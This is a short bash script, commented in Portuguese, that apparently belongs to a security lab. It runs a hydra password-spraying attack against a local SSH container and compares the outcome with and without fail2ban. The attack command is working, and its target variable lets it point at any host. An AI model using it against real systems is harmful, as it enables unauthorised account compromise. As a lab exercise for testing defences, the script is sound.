#!/usr/bin/env bash
# Cenário 4: password spraying contra o contentor SSH do laboratório.
# Poucas palavras-passe comuns contra muitos utilizadores (-u: cada palavra-passe
# é experimentada em todos os utilizadores antes de passar à seguinte).
#
# Uso:  ./scripts/ssh-spray.sh
#   Sem defesa:  docker compose up -d ssh                      (FAIL2BAN=0)
#   Com defesa:  FAIL2BAN=1 docker compose up -d --force-recreate ssh
set -euo pipefail

ALVO="${ALVO:-127.0.0.1}"
PORTA="${PORTA:-2222}"

echo "[lab] Alvo: ${ALVO}:${PORTA} | utilizadores: $(wc -l < wordlists/users.txt) | palavras-passe: $(wc -l < wordlists/spray.txt)"
time hydra -L wordlists/users.txt -P wordlists/spray.txt -u -t 1 -V -s "$PORTA" "$ALVO" ssh
